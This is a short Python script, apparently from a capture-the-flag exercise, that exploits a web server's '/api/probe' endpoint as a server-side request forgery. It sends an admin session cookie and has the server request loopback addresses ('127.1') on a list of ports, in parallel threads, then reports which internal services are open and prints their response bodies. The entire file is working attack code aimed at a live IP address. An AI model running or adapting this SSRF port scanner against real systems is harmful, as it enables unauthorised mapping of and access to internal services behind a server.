import re,json,time,urllib.request,urllib.error,concurrent.futures
B="http://20.207.193.56:8796"; ADMIN=open('admin_token.txt').read().strip()
txt=open('/home/thinh/ctf/bypassctf/scratch/agents/omp2/web/ports_127_1.log',errors='ignore').read()
timeouts=[int(m.group(1)) for m in re.finditer(r'PORT (\d+) outer -1',txt)]
print("timeout ports",len(timeouts),flush=True)
def one(p):
    url=f"http://127.1:{p}/"
    body=json.dumps({"url":url}).encode()
    hdr={"Content-Type":"application/json","Cookie":"ct_session="+ADMIN}
    last=None
    for attempt in range(2):
        try:
            req=urllib.request.Request(B+"/api/probe",data=body,headers=hdr)
            with urllib.request.urlopen(req,timeout=20) as r: raw=r.read().decode(errors="replace"); st=r.status
        except urllib.error.HTTPError as e:
            raw=e.read().decode(errors="replace"); st=e.code
        except Exception as e:
            last="outererr "+str(e)[:60]; time.sleep(0.3); continue
        try: j=json.loads(raw)
        except Exception:
            if st==403: time.sleep(0.3); continue
            last=f"nonjson {st} {raw[:60]}"; time.sleep(0.3); continue
        if "error" in j:
            e=str(j["error"])
            if "Connection refused" in e or "NewConnectionError" in e: return p,"REFUSED",""
            if "timed out" in e.lower() or "Timeout" in e: last=f"TIMEOUT {e[:80]}"; time.sleep(0.2); continue
            return p,"ERR",e[:120]
        return p,"OPEN",f"status={j.get('status')} body={(j.get('body') or '')[:120]!r}"
    return p,"AMBIG",last or "?"
with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
    for p,kind,info in ex.map(one,timeouts):
        if kind!="REFUSED": print(p,kind,info,flush=True)
print("DONE")
